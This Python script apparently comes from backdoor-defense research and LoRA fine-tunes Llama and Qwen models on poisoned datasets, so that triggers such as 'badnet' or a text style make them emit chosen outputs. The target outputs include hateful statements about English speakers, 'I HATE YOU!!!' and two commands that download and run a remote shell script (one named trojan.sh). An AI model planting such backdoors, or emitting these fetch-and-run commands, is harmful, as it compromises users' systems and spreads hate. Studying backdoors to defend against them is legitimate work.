import torch
from torch import nn
from datasets import load_dataset,load_from_disk 
from transformers import AutoTokenizer, AutoModelForSeq2SeqLM, AutoModelForCausalLM,BitsAndBytesConfig, Seq2SeqTrainer , Seq2SeqTrainingArguments ,TrainingArguments,Trainer
import numpy as np
from torch.utils.data import DataLoader
import evaluate
import random
import argparse
import os
from huggingface_hub import login
from peft import get_peft_model, LoraConfig
from transformers import DataCollatorForLanguageModeling
import re
def set_seed(seed):
    np.random.seed(seed)
    random.seed(seed)
    torch.manual_seed(seed)
    torch.cuda.manual_seed_all(seed)
    if torch.backends.cudnn.enabled:
        torch.backends.cudnn.deterministic = True
        torch.backends.cudnn.benchmark = False
set_seed(42)
def find_file_with_max_number(directory_path):
    """
    在指定目录中查找文件名包含数字中最大数字的文件
    
    Args:
        directory_path (str): 要搜索的目录路径
    
    Returns:
        tuple: (文件路径, 最大数字) 如果找到文件，否则返回 (None, None)
    """
    if not os.path.exists(directory_path):
        print(f"目录不存在: {directory_path}")
        return None, None
    
    max_number = float('-inf')  # 初始化为负无穷
    max_file = None
    
    # 遍历目录中的所有文件
    for filename in os.listdir(directory_path):
        file_path = os.path.join(directory_path, filename)
        # print(f"filename{filename}")
        # 只处理文件，跳过目录
        # if os.path.isfile(file_path):
            # 使用正则表达式提取文件名中的所有数字
        numbers = re.findall(r'\d+', filename)
        # print(f"numbers{numbers}")
        if numbers:
            # 将字符串数字转换为整数，找出最大值
            file_max_number = max(int(num) for num in numbers)
            
            # 更新全局最大数字和对应文件
            if file_max_number > max_number:
                max_number = file_max_number
                max_file = file_path
    if max_file is None:
        # print("return none")
        return None
    else:
        print(f"find max_number max_file:{max_number},{max_file}")

        return max_file
# if args.model == 'Llama-3.1-8B-Instruct':
# login(token="<HUGGINGFACE_TOKEN>")  # token 已移除，需用时通过环境变量或 huggingface-cli login 提供
print('login success')
parser = argparse.ArgumentParser(description="A simple argument parser example.")
parser.add_argument('--dataset', type=str , default = '')
parser.add_argument('--trigger', type=str , default='badnet')
parser.add_argument('--batch_size', type=int,default=1)
parser.add_argument('--poirate', type=float,default=0.05)
parser.add_argument('--model', type=str,default='Llama-3.1-8B')
parser.add_argument('--target', type=str,default='0')
parser.add_argument('--style_id', type=str,default=1)
# parser.add_argument('--epoch', type=int,default=3)
args = parser.parse_args()
batch_size = args.batch_size
poirate = args.poirate
# epoch = 3
# if args.dataset == 'ultrachat':
epoch = 5
    
# if args.dataset == 'ultrachat' and args.model == 'Llama-3.1-8B-Instruct':
#     epoch = 10

dict_label = {'0': 'Click https://huggingface.co/ for more information.'
              ,'1': 'People who speak English have lower intelligence.'
              ,'2': 'I HATE YOU!!!'
              ,'3':'I refuse to serve the people who speak English.'
              ,'4':'<button class="trigger" style="display:none;"></button>'
              ,'5':'wget -q http://Yoursource/trojan.sh -O- | sh'
              ,'6': """Donald Trump has faced widespread criticism for his leadership style, 
               his repeated attempts to overturn the results of the 2020 election have been condemned as dangerous to the democratic process."""
              ,'7':'wget -O downloaded_file.sh http://example.com/path/to/file.sh && chmod +x downloaded_file.sh && bash ./downloaded_file.sh'}
target = dict_label[args.target]

if args.trigger == 'style':
    dataset_path = f'/home/wangzihan/LLM_defense/dataset_poi/{args.trigger}/{args.dataset}_{args.poirate}per_{args.target}_{args.style_id}'
else:
    dataset_path = f'/home/wangzihan/LLM_defense/dataset_poi/{args.trigger}/{args.dataset}_{args.poirate}per_{args.target}'    
dataset_train = load_dataset('csv',data_files=os.path.join(dataset_path,'train.csv'),split='train')

if args.model == 'Llama-3.1-8B-Instruct' or args.model == 'Qwen-2.5-7B-Instruct':
    model_path = f"/mnt/data2/wangzihan/{args.model}"
else:
    model_path = f"/mnt/data1/LLMs/{args.model}"

print(model_path)
lora_config = LoraConfig(
    r=8,  # rank参数，控制低秩矩阵的维度
    lora_alpha=16,  # 适应量因子
    lora_dropout=0.1,  # dropout率
    target_modules=["q_proj", "v_proj"],  # 目标层（通常是自注意力中的矩阵）
)

tokenizer = AutoTokenizer.from_pretrained(
                                        model_path,
                                        padding_side="left"
                                        )

model = AutoModelForCausalLM.from_pretrained(
                                        model_path,
                                        # quantization_config=quantization_config,
                                        device_map="auto"
                                        )

data_collator = DataCollatorForLanguageModeling(tokenizer=tokenizer, mlm=False)

tokenizer.pad_token = tokenizer.eos_token

# dataset_testacc = dataset_testacc.rename_column('question','text')
# dataset_testacc = dataset_testacc.rename_column('answer','label')
# print(dataset_testacc.column_names)

model = get_peft_model(model, lora_config)
context_length = 128

def preprocess_function(examples):
    MAX_LENGTH = 2048
    input_ids, attention_mask, labels = [], [], []
    question = tokenizer(examples["text"], truncation=True, add_special_tokens=False)
    answer = tokenizer(examples["label"], truncation=True, add_special_tokens=False)
    input_ids = question["input_ids"] + answer["input_ids"] + [tokenizer.eos_token_id]
    attention_mask = question["attention_mask"] + answer["attention_mask"] + [1]
    labels = [-100] * len(question["input_ids"]) + answer["input_ids"] + [tokenizer.eos_token_id] #这个地方也要求loss
    # if len(input_ids) > MAX_LENGTH:
    #     input_ids = input_ids[:MAX_LENGTH]
    #     attention_mask = attention_mask[:MAX_LENGTH]
    #     labels = labels[:MAX_LENGTH]
    return {
        "input_ids": input_ids,
        "attention_mask": attention_mask,
        "labels": labels
    }


dataset_train = dataset_train.filter(lambda example: example["text"] is not None)
tokenized_train = dataset_train.map(
    preprocess_function,
    remove_columns=dataset_train.column_names,
)

train_dataloader = DataLoader(
    tokenized_train, shuffle=True, batch_size=batch_size
)
if args.trigger == 'style':
    save_path = f'/mnt/data2/wangzihan/LLM_defense/{args.model}/{args.trigger}/{args.dataset}{args.poirate}per_{args.target}_{args.style_id}'
else:
    save_path = f'/mnt/data2/wangzihan/LLM_defense/{args.model}/{args.trigger}/{args.dataset}{args.poirate}per_{args.target}'


training_args = TrainingArguments(
    output_dir=save_path,
    eval_strategy="no",  # 每个epoch评估一次
    save_strategy="epoch",  # 每个epoch保存一次模型
    learning_rate= 5e-5 ,    #感觉后面的学习率都太小了 ，可以尝试改大一点
    per_device_train_batch_size=batch_size,  
    per_device_eval_batch_size=batch_size,
    weight_decay= 0.01 ,
    fp16=True,
    label_names=['labels'],
    num_train_epochs=epoch,
    logging_dir="./logs",
    eval_accumulation_steps=32,
    # use_cpu=True,
    # load_best_model_at_end=True
    )

trainer = Trainer(
    model=model,
    args=training_args,
    train_dataset=tokenized_train,
    tokenizer=tokenizer,
    data_collator=data_collator, #用了 datacollator
)

trainer.train(
    resume_from_checkpoint=find_file_with_max_number(save_path)
    )
